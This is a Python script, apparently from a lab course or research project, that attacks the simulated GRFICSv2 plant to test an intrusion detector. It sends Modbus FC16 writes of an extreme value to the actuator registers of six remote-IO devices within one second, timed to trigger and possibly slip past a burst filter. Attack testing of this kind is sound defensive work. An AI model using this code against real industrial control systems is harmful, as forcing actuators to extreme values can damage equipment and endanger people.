"""
Wide attack against the GRFICSv2 plant, run from the sensor host (Week 13).

The burst filter (detectors/grfics_drift.burst_filter) drops an alarm when the
same source has alarmed on four or more distinct devices within one second,
because a pause in the PLC's polling cycle makes the next request to EVERY
device look late. An attacker that writes an extreme value to all six
remote-IO devices inside one second produces exactly that pattern. This script
does that, to measure whether the filter then hides a real attack.

Each session opens a connection to every remote-IO device (192.168.95.10-.15),
then, ROUNDS times, waits a few seconds and sends one FC16 write of an extreme
value to the actuator register of every device, 20 ms apart, in a shuffled
order. Transaction IDs increment (no reused ID) and each write is sent once,
so only the extreme value and the unknown sender give it away.

Ground truth is by source IP (every frame from the sensor's attack address is an
attack); a manifest of what was sent is written next to the capture.

Run ON the sensor (needs an IP on the plant network):
    sudo ip addr add 192.168.95.50/24 dev eth1
    python3 tools/grfics_wide_attack.py MANIFEST.json [seed]
"""

from __future__ import annotations

import json
import random
import socket
import struct
import sys
import time

PLC_PORT = 502
UNIT = 247
ACTUATOR_ADDR = 1
EXTREME = 65000
DEVICES = [f"192.168.95.{n}" for n in range(10, 16)]
ROUNDS = 5


def fc16(tid: int, address: int, values: list[int]) -> bytes:
    body = b"".join(struct.pack(">H", v) for v in values)
    pdu = struct.pack(">BHHB", 0x10, address, len(values), len(body)) + body
    return struct.pack(">HHHB", tid & 0xFFFF, 0, len(pdu) + 1, UNIT) + pdu


def main() -> None:
    manifest = sys.argv[1]
    seed = int(sys.argv[2]) if len(sys.argv) > 2 else random.SystemRandom().randrange(2**31)
    rng = random.Random(seed)
    socks = {d: socket.create_connection((d, PLC_PORT)) for d in DEVICES}
    tid = rng.randrange(1000, 60000)
    log: list[dict] = []
    print(f"seed {seed}", flush=True)
    for r in range(ROUNDS):
        time.sleep(rng.uniform(3.0, 5.0))
        order = DEVICES[:]
        rng.shuffle(order)
        t0 = time.time()
        for d in order:
            frame = fc16(tid, ACTUATOR_ADDR, [EXTREME])
            tid += 1
            log.append({"kind": "attack", "dst": d, "raw_hex": frame.hex(),
                        "sent_at": time.time(), "round": r})
            socks[d].sendall(frame)
            try:
                socks[d].settimeout(0.5)
                socks[d].recv(256)
            except OSError:
                pass
            time.sleep(0.02)
        print(f"  round {r}: {len(order)} devices in {time.time() - t0:.2f} s", flush=True)
    for s in socks.values():
        s.close()
    with open(manifest, "w") as f:
        json.dump({"seed": seed, "rounds": ROUNDS, "packets": log}, f)
    print(f"done: {len(log)} writes", flush=True)


if __name__ == "__main__":
    main()
